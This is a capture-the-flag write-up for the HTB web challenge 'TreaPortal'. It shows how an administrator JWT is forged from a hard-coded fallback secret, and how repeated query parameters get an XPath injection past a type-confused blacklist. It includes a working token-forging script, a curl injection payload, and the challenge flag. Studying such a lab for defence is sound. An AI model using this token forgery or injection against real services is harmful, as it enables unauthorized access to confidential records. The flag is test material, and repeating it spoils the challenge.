# HTB Challenge: TreaPortal

**Difficulty:** Easy  
**Challenge rating:** 4.8/12  
**XP:** 260  
**Released:** 2 October 2026  
**Target:** `154.57.164.70:32581`  
**Category:** Web / API security  
**Status:** Solved

## Overview

TreaPortal is a web API challenge about a vulnerable user lookup endpoint. The application migrated to a new stack, but the endpoint combines unsafe handling of repeated query parameters, a type-confused validation check, an ineffective XPath-injection blacklist, and a weak fallback JWT secret.

The successful chain is:

1. Sign an administrator JWT using the hard-coded fallback secret `secret-password`.
2. Send the token in the `Authorization` header.
3. Pass two `username` query parameters. Fastify parses the repeated parameter as an array, which slips past the endpoint's string-only username authorization check.
4. Put an XPath boolean expression in the first array element. The blacklist checks array elements for exact equality rather than searching inside their contents, so the injected expression is not rejected.
5. The resulting XPath query matches the administrator record and returns the flag.

The challenge scenario asks how an attacker accessed confidential information. It is not a single isolated bug: the exposed flag is obtained by chaining authentication weakness and input-validation/type-handling flaws.

## Target and Request Setup

The target was reachable over HTTP at the host and port supplied by the challenge. The vulnerable endpoint is `/api/user`. First, a request without authorization confirms that the API requires a bearer token:

```http
GET /api/user?username=admin HTTP/1.1
Host: 154.57.164.70:32581
```

The API responds with `401 Unauthorized` and `FST_JWT_NO_AUTHORIZATION_IN_HEADER`. This means we need to understand the authentication behavior before we can exercise the vulnerable lookup.

## 1. Forge an Administrator JWT

The challenge's authentication middleware uses the following insecure fallback behavior:

```ts
secret: process.env.JWT_SECRET ? process.env.JWT_SECRET : 'secret-password'
```

When `JWT_SECRET` is unset in the deployed environment, the application signs and verifies tokens with the publicly guessable constant `secret-password`. Because the expected algorithm is HS256, anyone who knows this value can create a valid signature for a token claiming to be the administrator.

For this challenge, the token payload used was:

```json
{
  "username": "admin",
  "email": "admin@trea.htb",
  "role": "administrator"
}
```

The following Python snippet generates a compact HS256 JWT using only Python's standard library. It also sets the usual JWT header. The token is authorization material for this lab target; do not reuse the signing technique against systems you do not own or have permission to test.

```bash
TOKEN=$(python3 - <<'PY'
import base64
import hashlib
import hmac
import json


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")


header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "username": "admin",
    "email": "admin@trea.htb",
    "role": "administrator",
}
encoded_header = b64url(json.dumps(header, separators=(",", ":")).encode())
encoded_payload = b64url(json.dumps(payload, separators=(",", ":")).encode())
message = encoded_header + b"." + encoded_payload
signature = b64url(hmac.new(b"secret-password", message, hashlib.sha256).digest())
print((message + b"." + signature).decode())
PY
)
```

The `TOKEN` environment variable now contains a valid token under the deployment's fallback key. No third-party JWT package is required.

## 2. Exploit Repeated Query Parameters

The `/api/user` endpoint attempts to ensure that users can request only their own record by checking the type and value of the `username` query parameter. The relevant logical weakness is that the check expects a string, while repeated query parameters are parsed by Fastify as an array.

A request such as:

```text
?username=first&username=second
```

is represented as an array, conceptually:

```js
["first", "second"]
```

Since `typeof username` is then `"object"`, a condition guarded by `typeof username === 'string'` does not execute the intended string comparison against the username in the JWT. This lets the request reach the lookup without enforcing the normal user-to-token identity check.

The second part of the payload exploits the same array value in the XPath filter. The blacklist calls `input.includes(pattern)`. For a string, `includes` searches for a substring. For an array, it tests whether an array element exactly equals the supplied value. Thus patterns such as `'`, `or`, or `/` are not found inside an array item like `admin' or '1'='1`; the blacklist misses the injection.

Use the duplicate query parameter with an XPath expression in its first value and a second value after it:

```text
username=admin' or '1'='1&username=x
```

The application joins/coerces the array while constructing its XPath expression, resulting in a query equivalent to:

```xpath
//user[username='admin' or '1'='1,x']
```

The predicate contains the true condition `username='admin' or '1'='1`, so it matches the administrator record. The trailing `,x` comes from the second repeated parameter being coerced into the constructed value; it does not prevent the true predicate from matching.

## 3. Retrieve the Flag

Send the forged bearer token and both `username` values. `curl --get` together with two `--data-urlencode` options safely encodes the apostrophes and spaces while retaining the duplicate query parameter names:

```bash
curl -i --get 'http://154.57.164.70:32581/api/user' \
  -H "Authorization: Bearer $TOKEN" \
  --data-urlencode "username=admin' or '1'='1" \
  --data-urlencode 'username=x'
```

The target returned `HTTP/1.1 200 OK` and the administrator's user record, including the flag:

```json
{
  "username": "admin",
  "email": "admin@trea.htb",
  "salary": 15000,
  "role": "administrator",
  "flag": "HTB{0ad6b0554ab0d5fefe52c638fc37f20b}"
}
```

## Root Cause

There are several independent implementation mistakes that combine into this exploit:

- **Predictable signing key:** falling back to `secret-password` makes JWT signatures forgeable whenever production configuration is missing.
- **Type confusion in authorization:** the endpoint only compares the requested username with the JWT username when the value is a string. It does not reject arrays or normalize/reject duplicate parameters before making the authorization decision.
- **Blacklist bypass:** `includes` changes semantics for arrays. Substring checks on strings become exact element checks on arrays.
- **XPath injection:** user-controlled data is interpolated into an XPath expression rather than passed through a safe query mechanism or encoded as a literal.
- **Authorization based on input shape:** the endpoint's access decision can be influenced by how a query parameter is represented, rather than being enforced from the authenticated identity in a uniform way.

## Remediation

1. **Remove fallback secrets.** Require `JWT_SECRET` at startup and fail closed if it is missing. Generate a high-entropy secret and manage it through a secret manager or deployment configuration. Rotate it if a weak value has ever been used.
2. **Validate query parameters as a single string.** Reject arrays, objects, and repeated `username` keys with a client error. Do not let an unexpected parser type skip authorization logic.
3. **Authorize from the verified identity.** Validate the requested resource against the authenticated principal for every request, regardless of parameter shape. Prefer using the username or stable user ID from the verified JWT rather than trusting a client-provided identity.
4. **Avoid XPath string concatenation.** Use a library or query interface that safely binds/escapes values. If the API only needs a username lookup, use a direct lookup keyed by a validated username instead of constructing XPath.
5. **Do not rely on blacklists.** Denylisting substrings is fragile and particularly unsafe when input types are not constrained. Use strict schema validation, canonicalization, and safe query construction.
6. **Add regression tests.** Cover missing JWT configuration, forged tokens, scalar and repeated query parameters, malformed types, attempted XPath operators, and authorization attempts to read another user's record.

A defensive validation shape should reject non-string input before any comparison or query construction, for example:

```ts
if (typeof username !== "string") {
  return reply.code(400).send({ error: "username must be a single string" });
}

if (username !== request.user.username) {
  return reply.code(403).send({ error: "forbidden" });
}
```

That check is only one part of the fix: the JWT secret must also be mandatory, and any XPath query must still be built safely.

## Conclusion

The data exposure resulted from multiple layers failing together. A known fallback JWT secret allowed an attacker to claim the administrator identity; duplicate query parameters changed the input type and bypassed the username comparison; and the array-sensitive blacklist failed to detect XPath injection. Sending the repeated-parameter payload with the forged token returned the administrator record and the flag.

**Flag:** `HTB{0ad6b0554ab0d5fefe52c638fc37f20b}`
